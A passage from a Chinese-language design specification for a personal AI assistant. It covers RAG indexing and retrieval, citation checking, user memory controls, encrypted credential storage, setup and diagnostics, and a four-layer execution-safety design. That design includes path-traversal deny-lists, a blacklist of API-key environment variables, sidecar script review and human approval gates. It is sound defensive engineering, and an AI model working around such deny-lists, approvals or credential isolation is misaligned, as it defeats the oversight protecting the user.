     - **检索差异化**：**无论篇数是否超过 25 篇，始终以整篇单块入库 `knowledge.sqlite`（重点索引 `title + when_to_use + symptoms + tags` 而非步骤正文、禁止时间衰减、过滤 `deprecated`、严禁按字数切块，命中后整篇返回）**，同时参与 `search_knowledge(type: "all")` 与专项 `search_knowledge(..., type: "experience")`；
     - **少量期额外直显**：数量 $\le 25$ 篇（覆盖整个 1A/1B）时，额外在 `browse_knowledge_index` 中直接暴露全量 `id + when_to_use` 轻目录清单供模型按需整篇 `read`；明确在**复杂任务启动前**与**工具/脚本连续报错排错时**主动触发检索。

### 3.3 1000+ Markdown & PDF 的 RAG 切分、混合检索与引用校验

1. **多格式解析分期、1A PDF 运行时依赖与云端 OCR 成本闸门**：
   - **1A 支持格式（全本地确定性解析，零 API 成本）**：
     - **Markdown / TXT**：保留 YAML frontmatter（`title`/`tags`/`date`/`aliases` 及可选提炼关联字段 **`source_doc`——支持单路径字符串或路径数组 `string | string[]`**，兼容相对 `assistant-workspace` 或省略 `evidence/` 前缀如 `raw_docs/foo.pdf`）、完整标题层级树（`H1 -> H2 -> H3`）与双链 **`[[...]]`**（支持 `[[路径/文件名]]` 与 `[[文件名|别名]]`，解析顺序为相对路径 → `knowledge/notes/` 内唯一文件名 → frontmatter `aliases`，重名时写后校验报歧义提醒补全子目录路径）；**零依赖确定性编码解码**（纯内存只读，不擅自改写原文件）：先检测 BOM（`UTF-8 BOM` / `UTF-16 LE/BE`），无 BOM 时用 `TextDecoder('utf-8', { fatal: true })` 严格校验，失败则回退 `TextDecoder('gb18030', { fatal: true })`（兼容 GBK），仍失败或检出二进制控制符（如 `\0`）则拒不入库并在 `file_manifest` 记为 `failed_corrupted`（错误码 `ENCODING_ERROR`）；
     - **纯文本层 PDF（显式声明 1A 依赖与混合 PDF 口径）**：通过本机 **`python3` + `pymupdf`**（`scripts/parse_pdf.py`，纳入 `/setup` 与 `/doctor` 检查；本机缺失时不阻塞启动与 Markdown/TXT 索引，仅将 `.pdf` 标为 `skipped_missing_parser` 并提示安装 `pip install pymupdf`）按页提取文本与标题结构，表格尽量转 Markdown 表格，严格保留精确页码 `page_num` / `page_range`，剔除跨页重复页眉页脚噪声。**1A 前移加密与逐页低文本密度检测**：加密 PDF 标 `skipped_encrypted`；逐页检测有效字符密度（`< 30` 字/页判为扫描页）——全扫描 PDF 标 `skipped_needs_ocr`；**文本 + 扫描混合 PDF** 在 1A 将文本页照常切块入库，同时在 `file_manifest` 标 `partial_needs_ocr` 并记录待 OCR 页码列表（正文保留页码占位 `[第 X 页为扫描件，待 OCR]`），留待 1B 开启 OCR 后仅补跑缺失扫描页。
   - **1B 扩展格式（`PA-MEM-05`）与 OCR 成本闸门**：
     - 扩展支持扫描版/混合版 PDF 缺失页（云端视觉/OCR）、`.docx`（保留标题与表格）、`.pptx`（按页提取正文与备注，记 `slide_range`）、`.html` 网页剪藏（抽正文留源 URL）、`.epub`（按章节切分）与独立图片笔记，统一存放于 `evidence/raw_docs/`（支持自由建子目录，保持 `knowledge/` 轻量化）；不支持格式在导入报告中列出，不静默跳过；
     - **云端 OCR 成本闸门与解析缓存**：解析 PDF 时复用 1A 逐页低文本密度检测结果（`< 30` 字/页）仅对扫描页送云端 OCR；单次自动送云端 OCR 设硬上限（默认 **$\le 10$ 页**），超过 10 页自动暂停报 `OCR_PAGE_LIMIT_EXCEEDED` 并报告扫描总页数，经用户确认或对指定目录内文件执行页码放行（如 `/reindex raw_docs/doc.pdf --pages 1-20`）后方可放行；**所有 1B 云端 OCR / 图片转写原始文本按源文件 `sha256` 持久缓存至 `evidence/parsed_cache/<sha256>.json`**，`index/` 删除全量重建或换嵌入模型时优先命中缓存零成本重切分，绝不重复扣费。
2. **结构感知递归切分（Chunking）**：
   - **边界优先级**：Markdown 严格按标题层级（`H1 -> H2 -> H3 -> 空行段落 -> 句子`）切分；PDF 按页及自然段切分并强制绑定 `page_num` / 跨页 `page_range`；
   - **原子块保护与超大块续块拆分**：代码块、Markdown 表格、公式块优先整块保留（单块上限放宽至 1200 tokens）；**超过 1200 tokens 的超大原子块按结构保真续块拆分**——超大 Markdown 表格按完整行拆分且**每个续块自动重复附带原始表头**（标注 `[表格续块 i/N]`），超大代码块/长公式按空行或完整行边界拆分并补齐围栏语言标记（标注 `[代码续块 i/N]`）；
   - **尺寸与重叠**：目标 **350–600 tokens**，常规上限 800 tokens；同章节相邻块保留约 15% 重叠，跨大章节不重叠；$< 80$ 字碎片自动并入同级相邻段；
   - **确定性结构前缀**：入索引前全量拼接 `[文档: {title} | 路径: {rel_path} | 章节: {h1 > h2 > h3} | 页码: {page_range} | 标签: {tags} | 更新: {date}]`（零 LLM 成本）。
3. **单库 `index/knowledge.sqlite` 混合检索与增量同步**：
   - **运行时选型前置核查（1A 开工第一项）与中文预分词查询策略**：开工前先在 Windows 环境核查确认 ① SQLite 驱动（优先 `node:sqlite`，备选 `better-sqlite3`）对 `FTS5` 与 `loadExtension` 加载 `sqlite-vec` 预编译 DLL 的支持；② **`sqlite-vec` 当前版本对 `type`/`dir`/`tags`/`date` 元数据预过滤的支持度**（若不支持原生预过滤，明确采用扩大过采样 Top-K 如 `30 → 120` 后再过滤，防元数据过滤导致稠密路掉空）；③ 运行环境 `Intl.Segmenter('zh-CN', { granularity: 'word' })` 可用（含 full-icu；若打包 standalone 二进制须单独验证）。应用层预分词避开的是中文分词扩展的编译与 ABI 坑，写入 FTS5 影子列 `content_segmented`（主表保留原始正文）；`sqlite-vec` 仍作为预编译 DLL 随包分发并在 `/doctor` 检查加载状态。**FTS5 安全转义与防 `AND` 零召回策略**：用户查询经 `Intl.Segmenter` 分词后，先过滤中英文停用词与标点，每个词元以双引号包裹并转义内部引号（严禁将原始用户输入直接拼入 `MATCH`），**普通词元之间使用 `OR` 连接交由 FTS5 `bm25()` 排序**（彻底避免自然语言问句因 FTS5 隐式 `AND` 缺一词即召回 0 条，尤其保障离线纯 FTS5 降级可用），同时对双引号精确短语与含 `_`/`-`/`.`/`/` 的代码/路径标识符保留高权重精确匹配。
   - **单库事务混合检索流水线**：FTS5（稀疏路）与 `sqlite-vec`（本地 Ollama `bge-m3` 稠密路）同驻 `index/knowledge.sqlite`：
     1. 可选元数据预过滤（`type`、目录、标签、时间区间；`sqlite-vec` 不支持预过滤时走过采样后过滤）；
     2. 双路并行召回：FTS5 Top-30 + `sqlite-vec` Top-30（**Ollama 离线降级**：当本地 `bge-m3` 不可用或超时时，自动降级为纯 FTS5 稀疏检索并在返回元数据中注明 `degraded: "fts_only"`，绝不阻断问答）；
     3. 本地 RRF 融合（`k = 60`，默认 `0.5 / 0.5`，精确路径/代码/引号提高 BM25 权重）取 Top-20；
     4. **国内第三方云端 Rerank（硬超时 3 秒）** 精排输出默认 **`top_k = 6`**（可配且支持单次传参覆盖，硬上限 `12`）；若未配置、离线或超时 3 秒，静默回退本地 RRF Top-K 并在调试信息中标注，绝不阻塞失败；
     5. 合并同文档相邻命中块，并应用**单文档及 `source_doc` 同源簇席位限流**：同一文档及通过笔记 frontmatter `source_doc`（兼容单值或数组）关联的「提炼笔记 + 原始资料」同源簇最多占 `ceil(top_k / 3)` 席（默认 Top-6 下最多 **2 席**），防止单一长文档或笔记/PDF 重复命中挤满全部席位；结果强制附带 `path`、`section`、`page_range` 与上下文摘要。
   - **`file_manifest` 指定目录增量同步、`_index.md` 自动维护与写后单文件即时索引**：不在 Windows 上启动易漏事件或占文件句柄的 `fs.watch` 常驻监听进程；仅扫描工作区固定白名单目录（**`knowledge/notes/`、`knowledge/experience/`、`evidence/raw_docs/`**，不支持外部自定义路径导入；明确排除 `knowledge/memory/`、`knowledge/skills/`、`knowledge/prompts/`、`.git/`，且 **`knowledge/notes/_index.md` 仅作标记区 `<!-- auto-index:start/end -->` 自动维护的目录 L0/L1 概览，保留区外手写说明，不切块入库**，于 `/reindex` 与笔记写后自动刷新）。在 `index/knowledge.sqlite` 中维护 `file_manifest (path, mtime_ms, size, sha256, status, vector_status, pending_ocr_pages, error_reason)` 表（`status` 取 `indexed | partial_needs_ocr | skipped_needs_ocr | skipped_encrypted | skipped_missing_parser | failed_corrupted | unsupported`，`vector_status` 取 `ready | pending`）与 `index_meta` 表，于 **`session_start` 后台异步扫描一次**，同时提供手动 **`/reindex`** 命令——仅对 `mtime` 或 `size` 变动的文件计算 `sha256` 重建分块，已标记跳过/失败且未改动的文件启动扫描直接略过防空转（1B 开启多格式与 OCR 后 `/reindex` 自动重扫 `unsupported`、`skipped_needs_ocr` 与 `partial_needs_ocr`），对外部已删除文件在单库事务内级联清理 FTS5 与向量记录。**本会话写后即时可见（防旧向量残留）**：凡由本助理工具（`write`/`edit`/`apply_note_changeset` 落盘/重命名/删除）变更白名单目录文件且当前实例持 `writer.lock` 时，自动触发该变更路径的**单文件毫秒级 FTS5 与 `file_manifest` 同步更新，并在同一事务内立即删除该文件旧的 `sqlite-vec` 向量记录、置 `vector_status = "pending"`**（确保紧接着的 `search_knowledge` 立刻可搜新内容且绝不混出已删旧向量），随后按 §1.5 低优先级异步补算 `bge-m3` 新向量并置 `ready`。
4. **Agentic RAG 工具接口与 `PA-CTX-05` 锚点校验**：
   - `search_knowledge(query, type?, dir?, tags?, top_k?)`：明确 `type?: "all" | "note" | "raw_doc" | "experience"`，**默认 `"all"`**；`experience/*.md` 入库时天然按整篇单块、仅索引元数据字段并过滤 `deprecated`，命中时整篇返回并附 `[type: experience]` 标识（需要专项检索时可传具体 `type`）
   - `memory_search(query, options?)`、`memory_get(id, includeRaw?)` 与 `profile_revoke(slot_key?, keyword?, item_id?, reason)`（1A 仅删不写的画像同步撤回工具）
   - `browse_knowledge_index(dir?)`（读取目录级 L0/L1 概览 `_index.md` 及 ≤ 25 篇时的轻量 `experience` 目录）
   - **事实/推断/假设区分（`KNO-005`）**：基于检索结果作答时，显式区分有出处支撑的事实、模型推断与未验证假设。
   - **引用锚点确定性校验（`PA-CTX-05`，保流式防重试死循环）**：要求模型引用资料使用统一结构化锚点（支持纯路径 `[来源: notes/foo.md]` 或带节/页/范围/ID 的 `[来源: notes/foo.md#标题]`、`[来源: raw_docs/bar.pdf#p12]`、`[来源: raw_docs/bar.pdf#p12-14]`、`[来源: memory:evt-xxx]`、`[来源: https://...]`）；`SourceIndex` 随会话树持久化并按活跃分支重放（隔绝废弃分支），覆盖工具检索/读取的文件、URL、PDF 页码、`memory_get` 展开的 M2 卡片、本轮新建文件与用户显式提及路径。**统一路径别名与页码范围校验**：校验前按别名映射规范化（`notes/` ↔ `knowledge/notes/`、`raw_docs/` ↔ `evidence/raw_docs/`、`experience/` ↔ `knowledge/experience/` 及 `cwd` 相对路径，统一正斜杠、Windows 大小写不敏感）；支持 PDF 跨页范围锚点（`#p12-14` / `#p12-p14`，校验起止页在文档有效页码内且与已检索页有交集）。代码层**仅校验确定性锚点存在性**（路径/URL/卡片 ID 是否存在于当前分支 `SourceIndex`、页码或标题锚点是否在元数据有效范围内；**标题锚点归一化规则**：对 `#` 后标题段去首尾空白、去 Markdown 修饰符、统一全半角标点与转小写后与文档元数据标题集合比对，同文档重名标题命中集合即通过，防假阳性误报），提取锚点时**自动忽略 Markdown 围栏代码块与行内代码**防止示例误报，不对正常语义转述做原文逐字比对。TUI 保持正常流式输出，生成完毕后 5ms 内完成校验——若发现编造路径或越界页码，不推翻整段重跑思考链（不设额外的严格重写模式），**仅在 TUI 回复末尾展示醒目的 `[引用核验警告: 以下引用未在本次检索证据中命中 — ...]` 并写入 Trace / `pi.appendEntry` 审计条目（绝不改写发往后续轮次 LLM 的持久化助手消息）**。

### 3.4 更新审批、用户记忆控制与凭证安全存储

- **单仓无分支更新策略与单文件/批量笔记审批**：保持 `knowledge/` 单一 Git 仓库常驻 `main` 分支，彻底消灭后台静默记记忆与切分支改笔记的 Git 冲突。M1 核心画像与 M2 情景记忆经各自受控通道静默增量落盘，后台提交**严格只对本次写入的具体文件路径执行 `git add -- <paths>` 后再 `git commit`**（严禁 `git add -A`），遇 `.git/index.lock` 冲突退避重试 3 次，仍失败则记 `LOCK_TIMEOUT` 延后至下次写入合并提交。笔记与经验文档变更按风险分级审批（均不再切换 Git 分支）：
  - **新建笔记（仅限 `knowledge/notes/`，单轮免审上限 $\le 3$ 篇）**：目标路径在 Windows 大小写不敏感判重下确认不存在、零覆盖风险时，单轮新建 $\le 3$ 篇免弹窗确认，直接落盘并附限定路径 Git commit（TUI 轻量通知，随时可回滚）；单轮新建超过 3 篇自动转批量 Changeset 汇总审批，防循环失控刷文件；
  - **`knowledge/experience/*.md` 全程强审**：**无论新建还是修改**，一律强制人工 Diff/Changeset 确认后落盘并提交限定路径 Git commit，绝不走新建笔记免审；
  - **修改 / 重命名 / 移动 / 删除已有笔记与批量 `apply_note_changeset`**：一律经人工确认后落盘并提交限定路径 Git commit——单文件改动经 `write`/`edit` 直接展示 `renderDiff` 确认；**批量整理**通过专用受控工具 **`apply_note_changeset(operations: [{ op: "create" | "edit" | "rename" | "delete", path, newPath?, content? }], commitMessage)`**（限定 `knowledge/notes/` 与 `knowledge/experience/`）提交，在 TUI 展示**单次汇总面板**（文件清单 + 纯键盘切看各文件 `renderDiff` + 支持「全部批准 / 剔除单个文件 / 全部取消」）。**TOCTOU 并发复核与部分写入回滚**：构建 Changeset 预览时记录每个已有目标文件的 `base_sha256`，用户批准后落盘前逐文件复核磁盘哈希未漂移（漂移则中止并报 `FILE_STALE_READ`）；写盘前先暂存待改文件临时备份，若中途任一文件写入失败（如 Windows 文件占用 `EBUSY`），立即回滚已写入文件并取消本次 Git commit，全部成功后打包生成 **1 条限定路径 Git commit** 便于整批回滚。
- **记忆用户控制（`MEM-005`）**：除直接编辑 Git 仓库内文件外，提供完整显式命令集（维持严格 Append-Only，不增设破坏不可变日志的 `/memory purge` 命令）：
  - M1 画像控制：`/memory list [--suppressed]`、`/memory show|add|edit|delete|lock|unlock`（`/memory add|edit` 自动置 `source: "user_manual"` 受用户权威保护；`lock` 置 `locked: true` 禁止任何自动静默更新或 LRU/TTL 淘汰，仅人工 `unlock` 或显式编辑删除）、`/memory undo [mutation_id]`（基于 `profile_mutations` 按单条 item 变更真逆向恢复最近一次或指定 M1 静默变更，指定历史 ID 前校验当前值一致性，撤销 `ADD`/`UPDATE` 写抑制表并处理归档去重与源候选抑制，撤销 `DELETE` 不拉黑）、`/memory unsuppress <id>`（按 `suppressed.yaml` ULID `id` 查看与解除误拉黑项）；支持对话内即时撤回（“别记这个”）经 1A `profile_revoke` 工具同步清理画像与候选池；
  - M2 情景控制：`/memory events [query]`（查看/检索近期情景卡片）、`/memory forget <evt_id>`（向当月 JSONL 追加指向卡片根 ID 的最小字段 `op: "DELETE"` 墓碑事件并立刻更新索引）、`/memory flush`（手动触发当前活跃主干蒸馏）、`/memory retry-failed`（查看、重跑或清理 `distill_jobs` 死信失败任务）；
  - **M1 + M2 全局记忆开关（`/memory off|on`）持久化与分层生效**：开关状态持久化于 `state/state.sqlite` 的 **`runtime_flags`** 表（WAL 下跨实例共享，重启后保持）：
    - **即时生效**：立即停止入队新的 M1 抽取、候选写入与 M2 蒸馏任务；**暂停消费** `distill_jobs` 中既有待处理任务（直到 `/memory on` 恢复，确保 `off` 后后台零记忆写盘与零云端记忆调用）；关闭期间产生的对话轮次标记为 `skipped_memory_off` 并推进跳过水位线（以后重新 `/memory on` 时**绝不翻旧账补抽**关闭期间对话；恢复消费此前暂停的旧 `pending` 任务时严格按入队固化切片 `(start_entry_id, end_entry_id)` 执行，**水位线严格单调递增不倒退**）；模型调用 `memory_search` / `memory_get` / `profile_revoke` 直接返回「记忆功能已关闭（`/memory off`）」提示（用户的显式 `/memory list|events|delete|forget` 管理命令仍可用）；
    - **下个会话生效**：取消静态前缀中的 `<user_profile>` 与 `<memory_toc>` 注入（不在活跃会话中途改写静态前缀以保 Prompt Cache，TUI 明确提示）。
- **凭证安全存储边界（`PA-SEC-08`；取消文本层脱敏 `PA-SEC-04`）**：个人自用场景移除强标识 PII 拦截、本地隐私隔离分流以及所有文本层明文凭证正则扫描/`[REDACTED]` 脱敏需求；安全保护聚焦于**系统自身 API Key 的加密存储与进程隔离**——DeepSeek、云端 Rerank、云端视觉、GLM Judge、搜索等 API Key 合并为单一 JSON 映射，使用 Windows DPAPI（`CurrentUser` 作用域）加密后存入 `%APPDATA%\pi-assistant\credentials.dat`，不放在工作区内、不进 Git、不随账号同步。**实现路径与并发护栏**：优先调用 Windows 自带 `powershell.exe` 强制带 **`-NoProfile -NonInteractive`** 参数执行 `[System.Security.Cryptography.ProtectedData]::Protect/Unprotect`（零 npm 原生依赖，禁止加载用户 `$PROFILE` 防额外打印污染 `stdout`；明文/密文一律经 `stdin`/`stdout` 并强制 **UTF-8 / Base64 编码**传输以规避中文 Windows 默认 GBK 代码页，严禁出现在命令行参数中）。进程启动时**单次调用 PowerShell 批量解密**缓存在主进程内存（避免逐 Key 启动多进程拖慢启动）；**多实例并发安全**：`/credentials set|remove` 写入 `credentials.dat` 时通过 `proper-lockfile` 串行加锁，其他存活实例在鉴权前检测文件 `mtime` 变更自动重新批量解密刷新缓存；若因重装系统、更换 Windows 账户或密文损坏导致解密失败，返回 `CREDENTIAL_ERROR` 并给出备份旧密文后经 `/setup` 或 `/credentials set` 重新录入的恢复指引；不写入 `pi` 明文 `auth.json` 或环境变量，运行时通过 `pi` 的 provider / API Key 解析扩展点动态注入；`assistant.config.json` 仅存凭据引用（如 `credentialRef: "pi-assistant/deepseek"`），检测到明文 Key 立即报错并提示迁移；提供 `/credentials set|list|remove`（`list` 不回显值，变更属 Hot-Reload 即时生效）；**子进程环境变量全量剥离**：凭证绝不传入沙箱、Sidecar、钩子、Git Bash 及其他子进程，启动子进程前按**内置已知云端 provider 环境变量黑名单（覆盖 `DEEPSEEK_API_KEY`、`OPENAI_API_KEY`、`ANTHROPIC_API_KEY`、`GLM_API_KEY`、`ZHIPU_API_KEY`、`RERANK_API_KEY`、`TAVILY_API_KEY` 等）+ 配置涉及的自定义键名**全量剔除，防止宿主机系统环境变量泄漏。
- **云端通道透明告知**：`/setup` 与 `/doctor` 清晰列出各云端通道（DeepSeek 主/异步模型、云端 Rerank、云端视觉/OCR、GLM Judge、联网搜索）的启用状态与数据流向，确保用户透明知情并可随时通过配置或 `/memory` 管理。

### 3.5 分级 `/setup` 初始化与 `/doctor` 一键体检（`PA-MEM-04`）

- **分级可跳过、幂等可重入的 `/setup` 向导**：
  - **1A 必填三项**：① 配置并校验 DeepSeek API Key（DPAPI 加密落盘）；② 校验本机 Ollama 连通性、**`OLLAMA_MAX_LOADED_MODELS >= 2` 双模型并发驻留配置**及 `qwen3-4b`、`bge-m3` 就绪状态——**缺失模型时给出精确 `ollama pull` 命令并询问是否立即拉取**（亦允许显式跳过进入纯 FTS5 / 无本地路由降级态）；③ 初始化四区目录（`evidence/`、`knowledge/`、`state/`、`index/`）与 `knowledge/` Git 仓库——**自动检测 `git.exe` 与 Git Bash，自动写入标准 `knowledge/.gitignore`（忽略 `.obsidian/`、`.DS_Store`、`Thumbs.db`、`*.swp`、`~$*` 等临时文件），若本机缺失全局 `user.name`/`user.email`，自动在 `knowledge/.git/config` 写入仓库局部默认身份（如 `pi-assistant <assistant@local>`，不污染用户全局 Git 配置）**；同时检测本机 **`python3` + `pymupdf`** 用于 1A PDF 解析（缺失时提示 `pip install pymupdf` 并允许先跳过以 Markdown/TXT 模式启动）；
  - **按需可跳过项与无 Docker 降级定义**：云端 Rerank Key、1B 云端视觉/OCR Key、1C GLM Judge Key 与 Docker 沙箱环境均允许跳过（后续随时重跑 `/setup` 补齐）。**明确无 Docker 两档运行策略与宿主联网告知**：场景 A（笔记/知识库整理）无需 Docker；无 Docker 时运行场景 B（数据处理/验证脚本）自动降级为**宿主机受控执行**——在 `/setup`、`/doctor` 与首次执行前**显式告知用户：宿主降级态下脚本具备宿主机联网能力，不再具备 Docker `--network=none` 断网隔离**；每次执行均过层 4 Sidecar + 层 3 人工审批，允许用户对**当前 `runId` 内同一工作目录的非破坏性脚本执行**勾选“本轮免重复确认”（仅跳过层 3 弹窗，**每次执行仍强制经过层 4 Sidecar 审查**，且当脚本内容被新建/修改或命中高危/外联/越界/写受控区外特征时立即重新触发层 3 必审），同时在 `<agent_status>` 与 `/doctor` 标明 `Sandbox: off (host-fallback)`；
  - **首次批量建索引（仅扫描工作区指定目录）**：不支持外部自定义路径导入；用户将已有 Markdown/TXT 放入 `knowledge/notes/`、原始 PDF 及 1B 多格式文档放入 `evidence/raw_docs/` 后，由 `/setup` 或 `/reindex` 仅扫描工作区白名单目录（`knowledge/notes/`、`knowledge/experience/`、`evidence/raw_docs/`），预估文件数量、格式分布与耗时，基于 `file_manifest` 按批次持久化进度，支持中断断点续建、限速避免占满 Ollama/CPU，并自动生成 `knowledge/notes/_index.md` 自动目录区，输出完整导入报告（成功 / 混合 PDF 局部待 OCR / 1A 纯扫描暂跳 / 缺 PDF 解析器暂跳 / 加密或损坏或编码异常 / 不支持格式清单）。
- **新增 `/doctor` 一键体检命令（1A，配置损坏时亦放行进入安全诊断模式）**：确定性检查 DeepSeek/Rerank 连通性、DPAPI 凭证批量加解密状态（检出 `pi` 明文 `auth.json` 或环境变量存在同 provider Key 时告警迁移）、Ollama 本地直连与代理绕过（检测 `127.0.0.1` / `localhost` 是否被系统代理劫持）及 **`OLLAMA_MAX_LOADED_MODELS >= 2` 与双模型（`qwen3-4b`/`bge-m3`）并发驻留健康度**、**Node.js 运行时版本合规性**、**`git.exe` 与 Git Bash (`bash.exe`) 可用性及 `knowledge/` 仓提交身份与 `.gitignore`**、**`python3` + `pymupdf`（1A PDF 解析依赖）可用性**、**工作区所在磁盘剩余空间（低于可配阈值默认 `2GB` 告警）**、`Intl.Segmenter('zh-CN')`（full-icu）可用性、`sqlite-vec` 扩展加载（含元数据预过滤能力）与 `index/knowledge.sqlite`/`memory_index.sqlite` 完整性、`state/writer.lock` 残留死锁检测（PID+启动时间校验已死亡时提示并支持清理）、**`state/state.sqlite` `PRAGMA integrity_check` 完整性与健康度**（损坏时支持备份坏库后新建空库，从 `evidence/sessions/` 恢复会话登记与基础水位线，并明示候选池/历史 `profile_mutations` 等临时运行态已重置，绝不触碰 `knowledge/`）及 `distill_jobs` 积压/`failed` 死信任务数量、**静态前缀体积（超 6,000 Tokens 输出分段明细）**、M1 画像 YAML 损坏槽位与保护项容量超限、`knowledge/experience/*.md` 单篇超 600 字告警、Docker 沙箱状态（无 Docker 提示 `Sandbox: off (host-fallback)` 及宿主联网风险告知），以及 `knowledge/memory/` Git 工作区是否干净（`knowledge/notes/` 存在未提交改动仅中性提示，不判为异常；磁盘备份由用户操作系统层自理，`/doctor` 不增设备份检查）；异常时输出标准 `AssistantErrorCode` 与修复建议。

---

## 4. 工具体系、多模态感知与执行安全（第 4 章）

### 4.1 能力表达、工具治理与一期核心工具集

遵循“**通用执行器 + Skills 优先，必要时退回专用工具**”与“**参数严格保真（严禁静默转义引号、改编码或私自追加参数）**”原则：

- **工具元数据与运行期治理（`TLS-001`、`TLS-007`、`TLS-009`）**：
  - 每个注册工具必须声明名称、用途、参数 schema、权限范围、风险等级（只读 / 可撤销写入 / 高影响）与版本号，缺少必要元数据的工具拒绝启用；
  - 支持查看各工具健康状态与按需单工具停用（分层生效：本会话 `tool_call` 执行拦截即时拒绝调用；Tool Definitions 静态前缀保持冻结以保 Prompt Cache，下个会话启动经 `setActiveTools()` 停止暴露该工具 schema）；
  - 有副作用的工具（文件写/改/删、外部 API 写操作、二期外部连接器写入）必须支持**幂等键或执行前状态检查**，防止瞬态重试或任务恢复引发重复副作用。
- **复用 `pi` 核心工具**：`read`（支持 offset/limit 与显式截断提示）、`grep`、`find`、`ls`、`write`、`edit`、`bash`（及容器化执行器）。
- **新增专用工具**：
  - 上下文与状态：`todo`（内置验收条件与受安全管线约束的 `verify_cmd`）、`search_session_history`
  - 宿主机受控操作：`host_git`、`open_with_default_app`、`clipboard_read` / `clipboard_write`（见 §4.5）
  - 知识与记忆：`search_knowledge`、`memory_search`、`memory_get`、`browse_knowledge_index`、`profile_revoke`（1A 仅删不写的画像同步撤回工具）、`apply_note_changeset`（批量笔记/经验 Diff 审批与 TOCTOU 校验落盘工具）
  - 外部调研：`web_search`、`fetch_url`（结果走 C1 落盘 + `<external_content source="...">` 来源包裹）
  - 多模态感知：`analyze_visual(file_path, question, page?)`（针对 PDF 复杂图表/扫描页/截图，内部调用**云端视觉 API**，仅返回针对问题的精炼文本分析，不将原图塞满 DeepSeek 主上下文；须校验**媒体输入上限 `MM-004`**：限制允许的图片/PDF 格式、单文件体积与单次最大页数，超限直接拒绝并明确说明限制）
  - 人工协作：`request_human_approval` / `request_human_input`（暂停等待人工确认，审批绑定动作快照并关联 `runId` 留存审计与批准/拒绝理由供第 9 章进化学习）
- **数据处理边界**：CSV/Excel/JSON/PDF 批量清洗与统计不拆成一堆专用工具，统一由 Agent 在 Docker 沙箱内写 Python 脚本执行 + 配合“数据处理 Skill”。

### 4.2 外部生态扩展策略与工具延迟加载

- **CLI + Skills 优先**：自定义能力优先封装为本地脚本/CLI + `SKILL.md`。
- **工具延迟加载、按需检索与 MCP 治理（`PA-TLS-03`、`SEC-012`）**：
  - **直接复用 `pi` 原生机制**：直接启用 `pi` 公开导出的 `createMcpExtension`（原生支持后台连接、`/mcp` 管理 UI 与 `tool_call`/`tool_result` 安全钩子）与 `createToolSearchExtension`，复用 `pi` 原生 `exposure: "deferred"`、`pi.setActiveTools()`（transcript `toolsAdded` 增量声明）与内置 `tool_search` / `ToolRanker` 接口，不自研 `mcp_call` 代理转发工具与重复 BM25；命中工具通过 `setActiveTools()` 原生激活并写入轨迹，天然保持会话黏性且在对话压缩、`/tree` 分支与跨进程恢复后不丢失。
  - **MCP 强制延迟与本地分级策略**：外部 MCP Server 工具**默认强制 `exposure: "deferred"`**（延迟启动与按需发现，不受工具总数 `< 20` 限制）；本地扩展工具按规模分级：
    - **L0（`< 20` 且总 Schema Token 低于阈值）**：本地工具全量注入；
    - **L1（`20–150`）**：直接复用 `pi` 原生 `Bm25Ranker`（精确名称/前缀匹配优先 + `Intl.Segmenter` 中英文分词 + 驼峰/符号标识符拆词，`< 10ms`）；
    - **L2（`> 150`）**：通过自定义 `ToolRanker` 复用本地 Ollama `bge-m3` 嵌入 + RRF（`k = 60`）混合召回（可选接 Rerank）。
  - **冷启动可发现性与缓存约束**：静态前缀仅注入极简能力目录（`命名空间 / MCP Server 名 + 一句话能力摘要`，不含具体工具 Schema）；已激活工具严格只追加不重排（支持 `supportsMidConvoToolAdditions` 的模型零缓存失效，DeepSeek 等仅首次激活新工具当轮触发一次前缀重算，后续轮次恢复缓存命中）。
  - **治理、安全联动与防呆**：被 `/tools disable` 停用或 `/mcp revoke` 撤销授权的工具实时从活跃集与可检索池剔除；延迟加载工具须带齐风险等级与权限范围元数据，激活后自动接入四层安全与 Sidecar 审批；检索空结果或低于阈值时返回可用命名空间列表并限制连续空搜次数（默认 2 次）；同时提供 `/mcp permissions` 与 `/mcp revoke <server>` 查看和一键撤销授权（一期覆盖 MCP，二期同步覆盖邮件/日历等连接器）。
- **供应链门槛**：接入任何第三方 Skill 或 MCP 前必须人工审查其描述与脚本内容并锁定版本，禁止静默自动更新。

### 4.3 四层执行安全与可回滚设计（一期全量落地）

摒弃粗放的静态权限标签，按“**作用边界 + 可逆性/自动回滚 + 执行后验证 + 独立旁路风控**”构建四层防线：

1. **层 1：输入校验与目录边界**
   - 所有文件工具统一复用 §1.3 Windows 路径规范化校验（防 `../`、软链接/junction、8.3 短名与 `\\?\` 路径穿越）；
   - **Deny-list 绝对优先于 `cwd` Allow-list**：模型常规文件工具永久禁止直接写入 `%APPDATA%\pi-assistant\`、`<assistant-workspace>/assistant.config.json`、`evidence/**`（`raw_docs/` 与 `artifacts/` 仅可读）、`state/**`、`index/**`、`knowledge/.git/**`、`knowledge/memory/**`、`knowledge/skills/**`、`knowledge/prompts/**`；盘符根目录、系统目录、`%USERPROFILE%`、`%APPDATA%` 及 `assistant-workspace` 本身/祖先目录启动时不自动授权 `cwd` 整子树可写；
   - 严格区分 **只读区**（`evidence/raw_docs/`、`artifacts/` 与历史原始轨迹，严禁写删）、**受控读写区**（非高危 `cwd`、`knowledge/notes/` 与强制人审的 `knowledge/experience/`）、**未授权区**（宿主机其余路径默认拒绝）。
2. **层 2：可逆变更的写前快照 + 写后自动验证**
   - **写前可回滚点**：修改 `knowledge/` 保持单一 Git 仓库常驻 `main` 分支，`knowledge/notes/` 单轮新建 $\le 3$ 篇免审直提交，已有笔记单文件或批量 `apply_note_changeset`（含 `base_sha256` TOCTOU 复核与失败回滚）经 `renderDiff` 确认后落盘并做限定路径 Git commit，`knowledge/experience/` 无论新建或修改均强制人工 Diff 审批；1A 即落地外部受控目录（`cwd`）写前自动备份至 `state/backups/`（单文件 $> 20\text{MB}$ 跳过自动备份并升级层 3 确认），供按文件单步倒序 `/undo-edit`（分离 `undo` 栈与独立 `redo` 槽）恢复；
   - **写后自动验证闭环**：写/改 Python 或 TypeScript 文件后自动执行语法检查/Linter；写/改 Markdown 笔记后自动校验 YAML frontmatter 语法与双链引用合法性，将结构化报错直接随工具结果返回模型立即自修。
3. **层 3：不可逆 / 越界 / 破坏性操作两段式确认与参数绑定（`SEC-004`、`SEC-009`）**
   - 删除文件、覆盖原始数据、高危 Shell 命令或越界访问，必须先展示精确命令、受影响文件清单或 diff 预览，经人工批准后方可执行；
   - **动作参数强绑定**：审批票据与 `{tool, canonicalArgs, targetScope}` 快照强绑定；若执行前目标、命令或参数发生任何变更，原审批自动失效，必须重新审批；
